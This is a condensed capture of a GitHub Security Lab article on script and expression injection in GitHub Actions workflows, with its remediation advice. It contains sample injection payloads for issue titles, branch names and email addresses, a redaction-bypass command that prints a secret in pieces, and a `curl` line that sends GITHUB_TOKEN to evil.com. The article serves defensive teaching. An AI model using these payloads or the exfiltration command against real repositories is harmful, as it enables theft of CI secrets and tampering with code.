# Keeping your GitHub Actions and workflows secure Part 2: Untrusted input — GitHub Security Lab (raw capture)

> Source: https://securitylab.github.com/resources/github-actions-untrusted-input/
> Publisher: GitHub Security Lab · Date: 2021-08-04
> Captured: 2026-12-16 via `tools/fetch_text.py` (full page read; condensed paraphrase). The page carries a note that CodeQL for GitHub Actions (public preview, changelog 2024-12-17) now finds these patterns.

Author: Jaroslav Lobacevski. Part 2 of 4 (Part 1: pwn requests; Part 3: building blocks; Part 4: new patterns and mitigations).

## Scope

Part 1 covered `pull_request_target`. Part 2 covers code and command injection in workflows that look safe. Every trigger gets a GitHub context with event data. Some fields (base repository name, changeset hash, PR number) are hard for an attacker to control. Many others are attacker-controlled.

## Fields to treat as untrusted input

`github.event.issue.title`, `github.event.issue.body`, `github.event.pull_request.title`, `github.event.pull_request.body`, `github.event.comment.body`, `github.event.review.body`, `github.event.pages.*.page_name`, `github.event.commits.*.message`, `github.event.head_commit.message`, `github.event.head_commit.author.email`, `github.event.head_commit.author.name`, `github.event.commits.*.author.email`, `github.event.commits.*.author.name`, `github.event.pull_request.head.ref`, `github.event.pull_request.head.label`, `github.event.pull_request.head.repo.default_branch`, `github.head_ref`.

## Vulnerable Actions

- Ekoparty 2020 CTF: a deliberately vulnerable Python action built a shell command from the issue body with `os.system('echo "%s" > /tmp/%s' % (body, notify_id))`. A crafted issue injected a shell command.
- Real example: `atlassian/gajira-comment` (v2.0.1). The action used lodash templates with `{{ }}`. Its README told users to write `${{ }}`. GitHub expands the expression first, then the action evaluates any `{{ }}` left in the comment text. A comment containing `{{ 1 + 1 }}` became `2`. Lodash templates can run arbitrary Node.js, so this was a double expression evaluation flaw.

## Script injections

- In `run:` steps, GitHub expands `${{ }}` into the temporary shell script before the shell runs. Example vulnerable step: `title="${{ github.event.issue.title }}"`. A title such as `a"; echo test` or a backtick command runs.
- Passing the same value as an action input (`with: title: ${{ ... }}`) is not injectable by itself, because the value is an argument and not part of a generated script.
- Less obvious sources: branch names (no spaces or colons, but `zzz";echo${IFS}"hello";#` is a valid name) and email addresses (RFC 5322 and 6854 allow forms like `" "@example.org` and a backtick command in the local part).

## Exploitability and impact

- `pull_request` workflows have read-only permission and no secrets. Other triggers (`issue_comment`, `issues`, `push`) differ.
- If a secret is set in `env:`, the attacker reads it with `printenv`. If a secret is used in a `run:` expression, the generated script is on disk. Action behavior varies: `docker login` stores credentials in `$HOME/.docker/config.json`; `gajira-login` uses `$HOME/.jira.d/credentials`; `actions/checkout` stores the token in `.git/config` unless `persist-credentials: false`.
- The repository token and any referenced secret are also in memory and can be harvested. GitHub scrubs unreferenced secrets from memory.
- Log redaction is not a security boundary. `echo ${SOME_SECRET:0:4}; echo ${SOME_SECRET:4:200};` bypasses it. An attacker can also send secrets to an external server with an HTTP request.
- The job token expires when the workflow ends, but an automated attack can use it within fractions of a second, for example `curl http://evil.com?token=$GITHUB_TOKEN`. The post shows a proof-of-concept Express server that uses the leaked token to overwrite `package.json` through the GitHub API (Octokit), and notes that releases could be changed too.

## Remediation

- Put the untrusted value in an intermediate environment variable: `env: TITLE: ${{ github.event.issue.title }}` then `run: echo "$TITLE"`. The value is then data, not script text. Quote shell variables.
- GitHub Security Lab CodeQL queries in `javascript/ql/src/experimental/Security/CWE-094`: `script_injections.ql` (precise for expression injection, no data flow across steps) and `pull_request_target.ql` (needs manual review). They need at least one JavaScript file in the repository and JavaScript analysis enabled.

## Conclusion

Workflows often run with write rights on untrusted input. Use the same defensive coding you use for other privileged code. Not all event context data is equally trustworthy.
